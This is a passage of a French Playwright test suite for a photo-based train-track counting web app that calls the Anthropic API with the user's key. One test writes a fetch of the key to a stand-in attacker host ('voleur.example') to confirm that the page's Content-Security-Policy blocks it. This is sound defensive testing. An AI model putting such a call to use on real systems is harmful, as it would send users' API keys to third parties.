  await champ.pressSequentially('abc')
  await expect(enregistrer).toHaveClass(/principal/)
  await champ.press('Enter')
  await expect(page.locator('#cle-retour')).toContainText('Cela ne ressemble pas à une clé Anthropic')
  // Le retour est amené au-dessus du menu à l'image suivante : on attend ce défilement.
  await expect.poll(() => sousLesYeux(page, '#cle-retour')).toBe(true)
  await champ.fill('')
  await champ.pressSequentially(CLE)
  await champ.press('Enter')
  await expect(page.locator('#cle-retour')).toContainText('Clé gardée en mémoire')
  expect(await sousLesYeux(page, '#cle-retour')).toBe(true)
})

test('pas plus de six photos, même en plusieurs fois, et c’est la photo choisie qui se retire', async ({ page }) => {
  await saisirCle(page)
  await ouvrirComptage(page)
  const couleurs = ['#aa0000', '#00aa00', '#0000aa', '#aaaa00', '#00aaaa', '#aa00aa', '#555555', '#eeeeee']
  const fichiers = []
  for (const [i, c] of couleurs.entries()) fichiers.push(await image(page, `rails-${i + 1}.png`, c, 40, 30))
  await page.getByLabel('Choisir des photos').setInputFiles(fichiers.slice(0, 4))
  await expect(page.locator('.photos img')).toHaveCount(4)
  await expect(page.getByText('Pas plus de 6 photos à la fois')).toHaveCount(0)
  await page.getByLabel('Choisir des photos').setInputFiles(fichiers.slice(4))
  await expect(page.locator('.photos img')).toHaveCount(6)
  await expect(page.getByText('Pas plus de 6 photos à la fois : les autres n’ont pas été gardées.')).toBeVisible()
  await expect(page.getByLabel('Choisir des photos')).toBeDisabled()

  const adresses = () => page.locator('.photos img').evaluateAll((l) => l.map((i) => (i as HTMLImageElement).src))
  const avant = await adresses()
  // Le bouton de retrait est sous la photo : il ne recouvre rien de l'image.
  const recouvrement = await page.locator('.photos li').first().evaluate((li) => {
    const i = li.querySelector('img')!.getBoundingClientRect()
    const b = li.querySelector('button')!.getBoundingClientRect()
    return b.top < i.bottom && b.bottom > i.top && b.left < i.right && b.right > i.left
  })
  expect(recouvrement).toBe(false)
  await page.getByRole('button', { name: 'Retirer la photo 2' }).click()
  await expect(page.locator('.photos img')).toHaveCount(5)
  expect(await adresses()).toEqual([avant[0], ...avant.slice(2)])
  await expect(page.getByLabel('Choisir des photos')).toBeEnabled()
  // Le focus reste dans la liste des photos.
  await expect(page.locator('.photos')).toBeFocused()
})

test('un fichier qui n’est pas une photo est écarté en le disant ; une photo illisible est désignée et bloque l’envoi', async ({ page }) => {
  const recues = await simuler(page, () => comptage([]))
  await saisirCle(page)
  await ouvrirComptage(page)
  await page.getByLabel('Choisir des photos').setInputFiles([
    await image(page, 'rails.png'),
    { name: 'notes.txt', mimeType: 'text/plain', buffer: Buffer.from('trois arbres') },
    { name: 'abimee.png', mimeType: 'image/png', buffer: Buffer.from('ceci n’est pas une image') },
  ])
  await expect(page.locator('.photos li')).toHaveCount(2)
  await expect(page.getByText('Un fichier n’est pas une photo : il n’a pas été gardé.')).toBeVisible()
  // La photo abîmée est dessinée comme telle, et nommée, avant tout envoi.
  await expect(page.locator('.photos li.illisible')).toContainText('Photo 2 illisible')
  await expect(page.getByRole('alert')).toContainText('La photo 2 est illisible')
  await expect(page.getByRole('button', { name: 'Envoyer et compter' })).toBeDisabled()
  expect(recues).toHaveLength(0)

  await page.getByRole('button', { name: 'Retirer la photo 2' }).click()
  await expect(page.getByRole('alert')).toHaveCount(0)
  // Aucune pièce reconnue : rien à verser.
  await envoyer(page)
  await expect(page.getByText('Aucune pièce reconnue')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Ajouter à la caisse' })).toBeDisabled()
  await expect(page.getByRole('button', { name: 'Remplacer la caisse…' })).toBeDisabled()
})

test('une photo que le navigateur affiche mais ne sait pas réduire : l’erreur est dite, rien ne part', async ({ page }) => {
  const recues = await simuler(page, () => comptage([]))
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await page.evaluate(() => {
    window.createImageBitmap = () => Promise.reject(new Error('essai'))
  })
  await envoyer(page)
  await expect(page.getByRole('alert')).toContainText('La photo 1 n’a pas pu être lue')
  // Elle est montrée : avec six photos, on ne devine pas laquelle.
  await expect(page.locator('.photos li.illisible')).toContainText('Photo 1 illisible')
  await expect(page.getByRole('alert').getByRole('button', { name: 'Réessayer' })).toHaveCount(0)
  expect(recues).toHaveLength(0)
})

/** Une réponse que le test libère quand il veut. */
function retenue() {
  let liberer!: () => void
  const attente = new Promise<void>((r) => (liberer = r))
  return { attente, liberer }
}

const TROIS_ARBRES = () => comptage([{ numero: 1, pieces: [{ id: 'arbre', quantite: 3, confiance: 'sure' }, { id: 'droite-longue', quantite: 165, confiance: 'moyenne' }], remarques: [] }])

test('« Arrêter » abandonne l’analyse, garde les photos et dit qu’elle a pu être facturée', async ({ page }) => {
  const r = retenue()
  const recues = await simuler(page, async () => {
    await r.attente
    return TROIS_ARBRES()
  })
  await saisirCle(page)
  await choisirPhotos(page, 2)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Analyse en cours' })).toBeVisible()
  await expect.poll(() => recues.length).toBe(1)
  await expect(page.getByText('Arrêter n’annule pas la dépense')).toBeVisible()
  await page.getByRole('button', { name: 'Arrêter' }).click()

  await expect(page.getByRole('heading', { level: 1, name: 'Compter avec des photos' })).toBeVisible()
  await expect(page.locator('.photos img')).toHaveCount(2)
  await expect(page.getByRole('alert')).toHaveCount(0)
  await expect(page.getByText('L’analyse a été interrompue. Elle a pu être comptée sur votre compte Anthropic.')).toBeVisible()
  // La réponse arrive trop tard : elle ne doit plus rien changer à l'écran.
  r.liberer()
  await page.waitForTimeout(800)
  await expect(page.getByRole('heading', { level: 1, name: 'Compter avec des photos' })).toBeVisible()
  await expect(page.getByRole('alert')).toHaveCount(0)
  expect(recues).toHaveLength(1)
})

test('l’attente montre le temps qui passe, même sans animation', async ({ page }) => {
  await page.emulateMedia({ reducedMotion: 'reduce' })
  const r = retenue()
  await simuler(page, async () => {
    await r.attente
    return TROIS_ARBRES()
  })
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await page.clock.install()
  await envoyer(page)
  const chrono = page.locator('.chrono')
  await expect(chrono).toHaveText('Depuis 0 s.')
  await page.clock.runFor(3000)
  await expect(chrono).toHaveText('Depuis 3 s.')
  await page.clock.runFor(60_000)
  await expect(chrono).toContainText('Depuis 63 s. C’est plus long que d’habitude')
  r.liberer()
})

test('une analyse payée n’est pas perdue en changeant d’onglet, ni en rechargeant la page', async ({ page }) => {
  const r = retenue()
  const recues = await simuler(page, async () => {
    await r.attente
    return TROIS_ARBRES()
  })
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect.poll(() => recues.length).toBe(1)
  // Un doigt d'enfant sur le menu pendant l'attente : l'analyse continue.
  await onglet(page, 'Idées').click()
  r.liberer()
  await onglet(page, 'Mes rails').click()
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  await expect(nombre(page, 'Arbre')).toHaveValue('3')

  // Corriger un nombre à trois chiffres : la frappe remplace l'ancien, sans zéro en trop.
  await nombre(page, 'Droite longue').click()
  await nombre(page, 'Droite longue').pressSequentially('150')
  await expect(nombre(page, 'Droite longue')).toHaveValue('150')
  await nombre(page, 'Arbre').click()
  await page.keyboard.press('Backspace')
  await expect(nombre(page, 'Arbre')).toHaveValue('')
  await nombre(page, 'Arbre').pressSequentially('12')
  await expect(nombre(page, 'Arbre')).toHaveValue('12')
  await expect(page.getByText('162 pièces dans ce comptage')).toBeVisible()

  // Le menu pendant la relecture, puis retour : la relecture et ses corrections sont là.
  await onglet(page, 'Réglages').click()
  await franchirLaPorte(page)
  await page.getByRole('button', { name: 'Reprendre le comptage' }).click()
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  await expect(nombre(page, 'Arbre')).toHaveValue('12')

  // « Photos » ne jette rien : on revient au comptage déjà fait sans nouvel envoi.
  await page.getByRole('button', { name: 'Photos', exact: true }).click()
  await expect(page.locator('.photos img')).toHaveCount(1)
  await page.getByRole('button', { name: 'Revenir au comptage déjà fait' }).click()
  await expect(nombre(page, 'Droite longue')).toHaveValue('150')

  // Page rechargée : « Mes rails » propose de relire le comptage, avec les corrections, sans rien renvoyer.
  await recharger(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Mes rails' })).toBeVisible()
  await page.getByRole('button', { name: 'Relire le comptage' }).click()
  await expect(nombre(page, 'Droite longue')).toHaveValue('150')
  await expect(nombre(page, 'Arbre')).toHaveValue('12')
  await expect(ligne(page, 'Droite longue').locator('.confiance')).toHaveText('À vérifier')
  // Les photos, elles, ne sont gardées nulle part.
  await expect(page.locator('.photos')).toHaveCount(0)
  expect(await page.evaluate(() => JSON.stringify(sessionStorage) + JSON.stringify(localStorage))).not.toMatch(/blob:|base64|\/9j\//)
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await expect(nombre(page, 'Arbre')).toHaveValue('12')
  expect(recues).toHaveLength(1)
  expect(await page.evaluate(() => sessionStorage.getItem('tchoutchou-relecture'))).toBeNull()
})

test('page rechargée pendant l’attente : l’analyse perdue est dite', async ({ page }) => {
  const r = retenue()
  const recues = await simuler(page, async () => {
    await r.attente
    return TROIS_ARBRES()
  })
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect.poll(() => recues.length).toBe(1)
  await recharger(page)
  await expect(page.getByText('Une analyse de photos était en cours quand la page s’est fermée')).toBeVisible()
  r.liberer()
})

test('une panne du service, puis un rechargement : aucune analyse perdue n’est annoncée', async ({ page }) => {
  await simuler(page, () => erreur(500, 'api_error'))
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect(page.getByText('est surchargé ou en panne')).toBeVisible()
  await expect.poll(() => page.evaluate(() => sessionStorage.getItem('tchoutchou-envoi'))).toBeNull()
  await recharger(page)
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible()
  await expect(page.getByText('Une analyse de photos était en cours')).toHaveCount(0)
})

test('clé refusée : après un passage par Réglages, les photos sont vraiment toujours là', async ({ page }) => {
  let bonne = false
  await simuler(page, () => (bonne ? TROIS_ARBRES() : erreur(401, 'authentication_error')))
  await saisirCle(page)
  await choisirPhotos(page, 2)
  await envoyer(page)
  await page.getByRole('alert').getByRole('button', { name: 'Ouvrir Réglages' }).click()
  await franchirLaPorte(page)
  const champ = page.getByLabel('Clé Anthropic')
  await expect(champ).toBeFocused()
  await champ.pressSequentially('sk-ant-bonne-0123456789-abcdefghijklmnop')
  await champ.press('Enter')
  bonne = true
  await page.getByRole('button', { name: 'Reprendre le comptage' }).click()
  await expect(page.locator('.photos img')).toHaveCount(2)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
})

test('dans « Mes rails » aussi, le champ garde ce qui est tapé', async ({ page }) => {
  await arriver(page)
  const champ = nombre(page, 'Droite longue')
  await champ.click()
  await champ.pressSequentially('12')
  await expect(champ).toHaveValue('12')
  await champ.click()
  await page.keyboard.press('ControlOrMeta+a')
  await page.keyboard.press('Backspace')
  await expect(champ).toHaveValue('')
  await champ.pressSequentially('7')
  await expect(champ).toHaveValue('7')
  await expect(page.getByText('7 pièces dans la caisse, dont 7 rails.')).toBeVisible()
})

test('le site mis en ligne ne laisse sortir de données que vers le service de comptage, et ne met rien de lui en cache', async ({ page }) => {
  await arriver(page)
  const regles = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content')
  expect(regles).toContain("script-src 'self'")
  expect(regles).toContain("connect-src 'self' blob: data: https://api.anthropic.com")
  // La règle entière, à l'identique : un hôte ajouté à la suite ne passe pas.
  expect((regles ?? '').split(';').map((r) => r.trim()).filter((r) => r.startsWith('connect-src'))).toEqual(["connect-src 'self' blob: data: https://api.anthropic.com"])
  expect(regles).not.toContain('*')
  // Un script qui voudrait envoyer la clé ailleurs est arrêté par le navigateur.
  const directive = await page.evaluate(
    () =>
      new Promise<string>((resolve) => {
        document.addEventListener('securitypolicyviolation', (e) => resolve(e.violatedDirective))
        void fetch('https://voleur.example/?cle=x').catch(() => undefined)
      }),
  )
  expect(directive).toBe('connect-src')
  // Le service worker ne télécharge pas d'avance le client du comptage, et n'a aucune règle de cache pour Anthropic.
  const sw = await (await page.request.get('/sw.js')).text()
  expect(sw).toContain('precacheAndRoute')
  expect(sw).not.toMatch(/analyse-/)
  expect(sw).not.toMatch(/anthropic|NetworkFirst|CacheFirst|StaleWhileRevalidate|NetworkOnly/i)
  // La seule route est celle qui rend la page elle-même hors ligne.
  expect(sw.split('registerRoute')).toHaveLength(2)
})

test('les réglages disent ce qui quitte l’appareil et ce qu’Anthropic en fait', async ({ page }) => {
  await arriver(page)
  await onglet(page, 'Réglages').click()
  await franchirLaPorte(page)
  await expect(page.locator('body')).not.toContainText('Rien n’est envoyé ailleurs')
  const donnees = page.locator('.donnees')
  await expect(donnees).toContainText('les photos choisies, la liste des pièces et vos mesures partent chez Anthropic')
  await expect(donnees).toContainText('peut les conserver, selon ses propres règles')
  await expect(donnees.getByRole('link')).toHaveAttribute('href', 'https://www.anthropic.com/legal/privacy')
  // Lisible : pas de ligne de plus de 34 rem.
  const rem = await page.evaluate(() => parseFloat(getComputedStyle(document.documentElement).fontSize))
  expect((await donnees.boundingBox())!.width).toBeLessThanOrEqual(34 * rem + 1)
})

test('après « Vider la caisse », l’annulation est sous les yeux', async ({ page }) => {
  await arriver(page)
  await page.getByRole('button', { name: /Ajouter Lillabo 50/ }).click()
  await page.getByRole('button', { name: 'Vider la caisse' }).scrollIntoViewIfNeeded()
  await deuxAppuis(page.getByRole('button', { name: 'Vider la caisse' }))
  await expect(page.getByRole('button', { name: 'Annuler ce changement' })).toBeVisible()
  await expect.poll(() => sousLesYeux(page, '.annulation')).toBe(true)
})

// ——— Revue finale : ce que les trois revues ont trouvé. ———

const TELEPHONE = { width: 390, height: 844 }
const DIX_TYPES = ['droite-longue', 'droite-courte', 'courbe-grande', 'courbe-petite', 'rampe', 'pilier', 'tunnel', 'gare', 'arbre', 'clochette-brio']

/** Une analyse réussie de `types` sortes de pièces, relecture ouverte. */
async function jusquALaRelecture(page: Page, types = 2, photos = 1) {
  const recues = await simuler(page, () =>
    comptage([{ numero: 1, pieces: DIX_TYPES.slice(0, types).map((id) => ({ id, quantite: 4, confiance: 'moyenne' })), remarques: [] }, ...Array.from({ length: photos - 1 }, (_, i) => ({ numero: i + 2, pieces: [], remarques: [] }))]),
  )
  await saisirCle(page)
  await choisirPhotos(page, photos)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  return recues
}

test('« L’oublier » ne jette pas un comptage payé d’un seul appui : il demande, et « Non » le garde', async ({ page }) => {
  await jusquALaRelecture(page)
  await nombre(page, 'Droite longue').click()
  await nombre(page, 'Droite longue').pressSequentially('40')
  await page.getByRole('button', { name: 'Photos', exact: true }).click()
  await page.getByRole('button', { name: 'Mes rails', exact: true }).first().click()
  const oublier = page.getByRole('button', { name: 'L’oublier' })
  await oublier.click()
  // Un appui d'enfant à côté de « Relire le comptage » : rien n'est perdu.
  expect(await page.evaluate(() => sessionStorage.getItem('tchoutchou-relecture'))).not.toBeNull()
  const question = page.locator('.question')
  await expect(question).toBeFocused()
  await expect(question).toContainText('Oublier ce comptage ?')
  await expect(question).toContainText('Il a été payé')
  await page.getByRole('button', { name: 'Non, le garder' }).click()
  await expect(question).toHaveCount(0)
  await expect(oublier).toBeFocused()
  // Une photo est restée choisie : « Relire le comptage » mène quand même à la relecture, pas à l'écran des photos.
  await page.getByRole('button', { name: 'Relire le comptage' }).click()
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  await expect(nombre(page, 'Droite longue')).toHaveValue('40')

  await page.getByRole('button', { name: 'Photos', exact: true }).click()
  await page.getByRole('button', { name: 'Mes rails', exact: true }).first().click()
  await oublier.click()
  await page.getByRole('button', { name: 'Oui, l’oublier' }).click()
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toHaveCount(0)
  expect(await page.evaluate(() => sessionStorage.getItem('tchoutchou-relecture'))).toBeNull()
})

test('« Annuler ce changement » après un versement rend aussi le comptage payé, même après rechargement', async ({ page }) => {
  await jusquALaRelecture(page)
  await nombre(page, 'Droite longue').click()
  await nombre(page, 'Droite longue').pressSequentially('40')
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await expect(page.getByText('44 pièces dans la caisse')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toHaveCount(0)
  await recharger(page)
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(page.getByText('dites ce qu’il y a dans la caisse')).toBeVisible()
  // Le comptage payé, avec ses corrections, attend de nouveau d'être relu.
  await page.getByRole('button', { name: 'Relire le comptage' }).click()
  await expect(nombre(page, 'Droite longue')).toHaveValue('40')
  await expect(nombre(page, 'Droite courte')).toHaveValue('4')

  // Versé de nouveau, puis la caisse corrigée à la main : il n'y a plus rien à annuler, donc plus rien à rendre.
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await page.getByRole('button', { name: 'Ajouter une pièce : Arbre' }).click()
  await expect(page.getByRole('button', { name: 'Annuler ce changement' })).toHaveCount(0)
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toHaveCount(0)
  await expect.poll(() => page.evaluate(() => JSON.stringify(sessionStorage))).not.toContain('droite-longue')
})

test('un coffret ajouté après le versement : son annulation ne rend pas le comptage, qui est resté dans la caisse', async ({ page }) => {
  await jusquALaRelecture(page)
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await page.getByRole('button', { name: /Ajouter Lillabo 20/ }).click()
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(page.getByText('8 pièces dans la caisse')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toHaveCount(0)
  // L'appui suivant annule le versement : le comptage payé est rendu à relire.
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(page.getByText('dites ce qu’il y a dans la caisse')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toBeVisible()
})

test('un versement suivi de « Vider la caisse » et d’un coffret : le comptage n’est rendu qu’au dernier appui, sans être compté deux fois', async ({ page }) => {
  await jusquALaRelecture(page)
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await deuxAppuis(page.getByRole('button', { name: 'Vider la caisse' }))
  await page.getByRole('button', { name: /Ajouter Lillabo 20/ }).click()
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(page.getByText('8 pièces dans la caisse')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toHaveCount(0)
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toBeVisible()
  // Versé de nouveau par-dessus un coffret : le versement est le plus ancien changement qui s'annule.
  await page.getByRole('button', { name: /Ajouter Lillabo 20/ }).click()
  await page.getByRole('button', { name: 'Relire le comptage' }).click()
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(page.getByRole('button', { name: 'Annuler ce changement' })).toHaveCount(0)
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toBeVisible()
})

test('deux onglets : la clé effacée dans l’un ne sert plus dans l’autre, et n’y revient pas', async ({ page, context }) => {
  await saisirCle(page, { seSouvenir: true })
  const autre = await context.newPage()
  const recues = await simuler(autre, () => TROIS_ARBRES())
  await autre.goto('/')
  await onglet(autre, 'Réglages').click()
  await franchirLaPorte(autre)
  await expect(autre.locator('#cle-etat')).toContainText('Une clé est enregistrée sur cet appareil.')

  await page.getByRole('button', { name: 'Effacer la clé' }).click()
  expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBeNull()
  // L'autre onglet, sans rechargement, le sait : il ne dit plus qu'une clé est là, et ne peut plus envoyer.
  await expect(autre.locator('#cle-etat')).toContainText('Aucune clé.')
  await onglet(autre, 'Mes rails').click()
  await autre.getByRole('button', { name: 'Compter avec des photos' }).click()
  await expect(autre.getByRole('heading', { name: 'Il manque une clé' })).toBeVisible()
  expect(recues).toHaveLength(0)

  // Une nouvelle clé, en mémoire seulement, puis « Annuler » : l'ancienne clé ne revient pas sur l'appareil.
  await autre.getByRole('button', { name: 'Saisir ma clé' }).click()
  await franchirLaPorte(autre)
  await autre.getByLabel('Se souvenir de la clé sur cet appareil').uncheck()
  await autre.getByLabel('Clé Anthropic').pressSequentially('sk-ant-autre-0123456789-abcdefghijklmnop')
  await autre.getByRole('button', { name: 'Enregistrer la clé' }).click()
  await expect(autre.locator('#cle-retour')).toContainText('Clé gardée en mémoire')
  await expect(autre.locator('#cle-retour').getByRole('button', { name: 'Annuler' })).toHaveCount(0)
  expect(await autre.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBeNull()

  // Dans l'autre sens : une clé enregistrée dans un onglet est connue de l'autre.
  await page.getByLabel('Clé Anthropic').pressSequentially(CLE)
  await page.getByLabel('Se souvenir de la clé sur cet appareil').check()
  await page.getByRole('button', { name: 'Enregistrer la clé' }).click()
  await expect(autre.locator('#cle-etat')).toContainText('Une clé est enregistrée sur cet appareil.')
})

test('deux appuis ne suffisent plus à payer : l’envoi attend un nombre qu’il faut savoir lire', async ({ page }) => {
  const recues = await simuler(page, () => TROIS_ARBRES())
  await saisirCle(page)
  await choisirPhotos(page, 2)
  await page.getByRole('button', { name: 'Envoyer et compter' }).click()
  const envoi = page.locator('.envoi')
  const champ = page.getByLabel(/tapez en chiffres/)
  // Un doigt d'enfant : le bouton, puis « Oui », sans rien taper.
  await page.getByRole('button', { name: OUI }).click()
  await expect(envoi.getByRole('alert')).toContainText('Tapez en chiffres le nombre écrit en lettres')
  await expect(champ).toBeFocused()
  // Un mauvais nombre, tapé touche par touche, reste dans le champ et ne part pas.
  await champ.pressSequentially('7')
  await expect(champ).toHaveValue('7')
  await champ.press('Enter')
  await expect(envoi.getByRole('alert')).toContainText('Ce n’est pas le bon nombre')
  await page.waitForTimeout(300)
  expect(recues).toHaveLength(0)
  await expect(page.getByRole('heading', { level: 1, name: 'Compter avec des photos' })).toBeVisible()
  // Le bon nombre, lu par l'adulte : la touche Entrée suffit.
  const ecrit = (await envoi.locator('.mot').textContent()) ?? ''
  await champ.fill('')
  await champ.pressSequentially(String(CODES.find(([lettres]) => lettres === ecrit)![1]))
  await champ.press('Enter')
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  expect(recues).toHaveLength(1)
})

test('la demande porte le repli annoncé au parent : son en-tête et son paramètre', async ({ page }) => {
  const recues = await jusquALaRelecture(page)
  const entetes = await recues[0]!.allHeaders()
  expect(entetes['anthropic-beta']).toContain('server-side-fallback-2026-07-01')
  expect(recues[0]!.postDataJSON().fallbacks).toBe('default')
})

test('relancer une analyse : la question dit que le comptage déjà relu sera remplacé', async ({ page }) => {
  const recues = await jusquALaRelecture(page)
  await page.getByRole('button', { name: /Reprendre les photos/ }).click()
  await page.getByRole('button', { name: 'Envoyer et compter' }).click()
  await expect(page.locator('.envoi')).toContainText('Le comptage déjà fait, avec vos corrections, sera remplacé par le nouveau.')
  await page.getByRole('button', { name: 'Ne pas envoyer' }).click()
  expect(recues).toHaveLength(1)
})

test('connexion coupée après le départ de la demande : le message ne promet pas que rien n’est parti', async ({ page }) => {
  let recues = 0
  await page.route(API, async (route: Route) => {
    if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers: CORS })
    recues += 1
    return route.abort('connectionreset')
  })
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  const alerte = page.getByRole('alert')
  await expect(alerte).toContainText('La connexion a été coupée')
  await expect(alerte).toContainText('a pu partir et être comptée sur votre compte Anthropic')
  await expect(alerte).not.toContainText('n’est pas partie')
  expect(recues).toBe(1)
})

test('sans réseau avant l’envoi : rien ne part, et le message le dit', async ({ page, context }) => {
  const recues = await simuler(page, () => TROIS_ARBRES())
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await context.setOffline(true)
  await page.getByRole('button', { name: 'Envoyer et compter' }).click()
  // Ni question d'argent, ni nombre à taper : on le sait déjà.
  await expect(page.getByRole('alert')).toContainText('Pas de réseau : l’analyse n’est pas partie.')
  await expect(page.locator('.envoi')).toHaveCount(0)
  const reessayer = page.getByRole('button', { name: 'Réessayer' })
  await expect(reessayer).toBeFocused()
  await reessayer.click()
  await expect(page.getByRole('alert')).toContainText('Pas de réseau')
  expect(recues).toHaveLength(0)
  await context.setOffline(false)
  await envoyer(page, 'Réessayer')
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  expect(recues).toHaveLength(1)
})

for (const types of [5, 10]) {
  test(`relecture de ${types} sortes de pièces : « Ajouter à la caisse » reste sous les yeux`, async ({ page }) => {
    await page.setViewportSize(TELEPHONE)
    await jusquALaRelecture(page, types)
    await expect(page.locator('.page > .pieces .piece')).toHaveCount(types)
    expect(await sousLesYeux(page, '.bouton.principal')).toBe(true)
    // En bas de page aussi, et sans rien recouvrir de la dernière ligne.
    await page.evaluate(() => window.scrollTo(0, document.documentElement.scrollHeight))
    expect(await sousLesYeux(page, '.bouton.principal')).toBe(true)
    await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
    await expect(page.getByText(`${types * 4} pièces dans la caisse`)).toBeVisible()
  })
}

test('six photos sur un téléphone : « Envoyer et compter » reste sous les yeux', async ({ page }) => {
  await page.setViewportSize(TELEPHONE)
  await saisirCle(page)
  await ouvrirComptage(page)
  const fichiers = []
  for (let i = 0; i < 8; i++) fichiers.push(await image(page, `rails-${i + 1}.png`, '#3f9a6f', 40, 30))
  await page.getByLabel('Choisir des photos').setInputFiles(fichiers)
  await expect(page.locator('.photos img')).toHaveCount(6)
  await expect(page.getByText('Pas plus de 6 photos à la fois')).toBeVisible()
  expect(await sousLesYeux(page, '.bouton.principal')).toBe(true)
})

/** La hauteur de barre collée que la page connaît (variable CSS « --barre »), en pixels ; NaN quand il n'y en a pas. */
const placeDeLaBarre = (page: Page) => page.evaluate(() => parseFloat(getComputedStyle(document.documentElement).getPropertyValue('--barre')))

test('relecture : un champ glissé derrière « Ajouter à la caisse » en ressort quand il reçoit le focus au clavier', async ({ page }) => {
  await jusquALaRelecture(page, 10)
  const barre = page.locator('.actions.collante')
  await expect(barre).toHaveCSS('position', 'sticky')
  const champ = page.locator('.page > .pieces .piece input').last()
  await focusDerriereLaBarre(page, champ, barre)
  await expect.poll(() => degage(champ)).toBe(true)
  // La place réservée est celle de la barre, mesurée.
  expect(await placeDeLaBarre(page)).toBeCloseTo((await barre.boundingBox())!.height, 0)
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await expect(barre).toHaveCount(0)
  // « Mes rails » a sa propre barre : la place réservée devient la sienne.
  const suite = page.locator('.barre-suite')
  await expect(suite).toHaveCSS('position', 'sticky')
  await expect.poll(async () => Math.abs((await placeDeLaBarre(page)) - (await suite.boundingBox())!.height)).toBeLessThan(1)
  // Et elle est rendue quand on quitte l'écran.
  await page.getByRole('button', { name: 'Idées', exact: true }).click()
  await expect.poll(() => placeDeLaBarre(page)).toBeNaN()
})

test('six photos choisies : un bouton « Retirer » glissé derrière « Envoyer et compter » en ressort quand il reçoit le focus au clavier', async ({ page }) => {
  await saisirCle(page)
  await choisirPhotos(page, 6)
  const barre = page.locator('.actions.collante')
  await expect(barre).toHaveCSS('position', 'sticky')
  const retirer = page.getByRole('button', { name: 'Retirer la photo 6' })
  await focusDerriereLaBarre(page, retirer, barre)
  await expect.poll(() => degage(retirer)).toBe(true)
  expect(await placeDeLaBarre(page)).toBeCloseTo((await barre.boundingBox())!.height, 0)
})

test('le parent sait ce qu’est une clé et ce que coûte une analyse, avant de payer', async ({ page }) => {
  await saisirCle(page)
  const reglages = page.locator('.cle')
  await expect(reglages).toContainText('Une clé est un long mot de passe')
  await expect(reglages).toContainText('« API key »')
  // Aucune analyse réelle n'a été facturée : ni l'un ni l'autre écran n'avance un montant.
  await expect(reglages).toContainText('Le prix n’a pas encore été mesuré')
  await expect(reglages).not.toContainText('centime')
  await choisirPhotos(page, 1)
  await page.getByRole('button', { name: 'Envoyer et compter' }).click()
  await expect(page.locator('.envoi')).toContainText('Le prix n’a pas encore été mesuré')
  await expect(page.locator('.envoi')).not.toContainText('centime')
})

test('à 320 px de large, ni « Mes rails » ni la relecture ne débordent', async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 568 })
  await arriver(page)
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(320)
  await simuler(page, () =>
    comptage([{ numero: 1, pieces: [{ id: 'droite-longue', quantite: 4, confiance: 'faible' }, { id: 'courbe-petite', quantite: 4, confiance: 'moyenne' }, { id: 'clochette-brio', quantite: 1, confiance: 'faible' }], remarques: [] }]),
  )
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(320)
  await page.getByText(/Pièces pas vues sur les photos/).click()
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(320)
  // Les boutons « + » sont dans l'écran.
  const droites = await page.locator('.compteur button:last-child').evaluateAll((l) => l.map((b) => b.getBoundingClientRect().right))
  expect(Math.max(...droites)).toBeLessThanOrEqual(320)
})

test('sur un téléphone, la carte d’une pièce « À recompter » garde sa marge', async ({ page }) => {
  await page.setViewportSize(TELEPHONE)
